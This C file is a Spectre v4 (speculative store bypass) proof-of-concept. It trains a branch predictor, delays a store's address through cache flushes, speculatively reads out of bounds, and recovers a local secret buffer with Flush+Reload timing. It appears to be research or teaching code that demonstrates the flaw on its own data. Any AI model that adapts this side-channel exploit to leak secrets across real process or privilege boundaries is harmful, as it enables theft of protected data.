/*
 * spectre.c - Spectre v4 (speculative store bypass) proof-of-concept.
 *
 * Runs on the local machine only. The victim is:
 *
 *     volatile size_t *p = slow_ptr;   // flushed: address is a DRAM miss
 *     *p = 0;                          // store whose address is not known yet
 *     if (idx < bound) {               // load of `bound`
 *         sink = probe_array[secret_buf[idx] * 4096];
 *     }
 *
 * In the attack call slow_ptr points at `bound`. The CPU must not wait for
 * the store address to be known: the memory disambiguator predicts that the
 * load does not overlap the pending store, so the load executes early and
 * reads the old value (1) of `bound`. The branch is predicted taken, the
 * body runs speculatively and caches probe_array[secret_buf[target]]. Later
 * the store lands (bound = 0) and the load is replayed, but the cache line
 * stays. The leak is recovered with Flush+Reload like ../spectre-v1.
 *
 * Build: gcc -O2 -Wall -Wextra -march=native src/spectre.c -o build/spectre
 * Run:   ./build/spectre [trials] [threshold_cycles] [--csv file.csv]
 */
#define _GNU_SOURCE
#include "../../common/spectre.h"

#define DEFAULT_TRIALS 1000

/* The bounds value. Starts at 1; the attack stores 0 into it through a
 * pointer whose address is not yet known. Own page. */
static volatile size_t bound __attribute__((aligned(4096))) = 1;

/* Harmless target for the training store. Own page. */
static volatile size_t scratch __attribute__((aligned(4096))) = 1;

/* The delayed store address. Flushed before the attack, so loading it is a
 * DRAM miss and the store address stays unknown for that time. Own page. */
static volatile size_t *volatile slow_ptr __attribute__((aligned(4096))) = &scratch;

/* One cache line (4 KiB apart) per possible byte value: 256 * 4096 = 1 MiB. */
static uint8_t probe_array[N_LINES * STRIDE] __attribute__((aligned(4096)));

/* --- The victim -------------------------------------------------------- */

__attribute__((noinline))
static void victim(size_t idx)
{
    volatile size_t *p = slow_ptr;  /* address of the store: not known yet */
    *p = 0;                         /* pending store: to `bound` in the attack */
    if (idx < bound) {              /* younger load: may bypass that store */
        sink = probe_array[(unsigned char)secret_buf[idx] * STRIDE];
    }
}

/* --- One attack attempt ----------------------------------------------- */

static void run_trial(size_t target, struct trial_result *out)
{
    /* 0. Reset `bound` to 1 (the last trial's attack stored 0 into it). */
    bound = 1;
    _mm_mfence();

    /* 1. Train: the store goes to `scratch`, not to `bound`, so the check
     *    is taken every time and the branch predictor learns "taken". */
    slow_ptr = &scratch;
    for (int r = 0; r < TRAIN_ROUNDS; r++)
        victim(0);

    /* 2. Point the delayed store at `bound`, then flush the probe lines,
     *    `bound`, and `slow_ptr`. The store address now stays unknown for
     *    about one DRAM miss, and the load of `bound` also comes from DRAM,
     *    so the load issues while the store is still unresolved. */
    slow_ptr = &bound;
    for (int i = 0; i < N_LINES; i++)
        _mm_clflush(&probe_array[i * STRIDE]);
    _mm_clflush((void *)&bound);
    _mm_clflush((void *)&slow_ptr);
    _mm_mfence();

    /* 3. Attack: out-of-bounds index. The stale load of `bound` (value 1)
     *    makes the check pass speculatively and caches probe_array[secret]. */
    victim(target);
    _mm_mfence();

    /* 4. Flush+Reload: find the two fastest cache lines. */
    reload_top2(probe_array, out);
}

/* --- Main ------------------------------------------------------------- */

int main(int argc, char **argv)
{
    struct options opt;
    uint64_t hit, miss;

    parse_options(argc, argv, DEFAULT_TRIALS, &opt);
    pin_cpu0();

    /* Fault in every probe page before we time anything. */
    for (int i = 0; i < N_LINES; i++)
        probe_array[(size_t)i * STRIDE] = 0;

    calibrate_flush(&probe_array[0], &hit, &miss);
    opt.threshold = pick_threshold(opt.threshold, hit, miss);

    size_t len = strlen(secret_buf);
    FILE *csv = open_csv(opt.csv_path);

    printf("Spectre v4 PoC (speculative store bypass)\n");
    printf("calibration : cached=%llu cycles, flushed=%llu cycles, threshold=%llu\n",
           (unsigned long long)hit, (unsigned long long)miss,
           (unsigned long long)opt.threshold);
    printf("attacking   : secret_buf[1..%zu], %d trials per byte\n",
           len - 1, opt.trials);
    if (csv != NULL)
        printf("csv         : %s\n", opt.csv_path);
    printf("\n");

    int correct = attack_secret(len, opt.trials, opt.threshold, csv, run_trial);
    if (csv != NULL)
        fclose(csv);

    return (correct == (int)(len - 1)) ? 0 : 1;
}
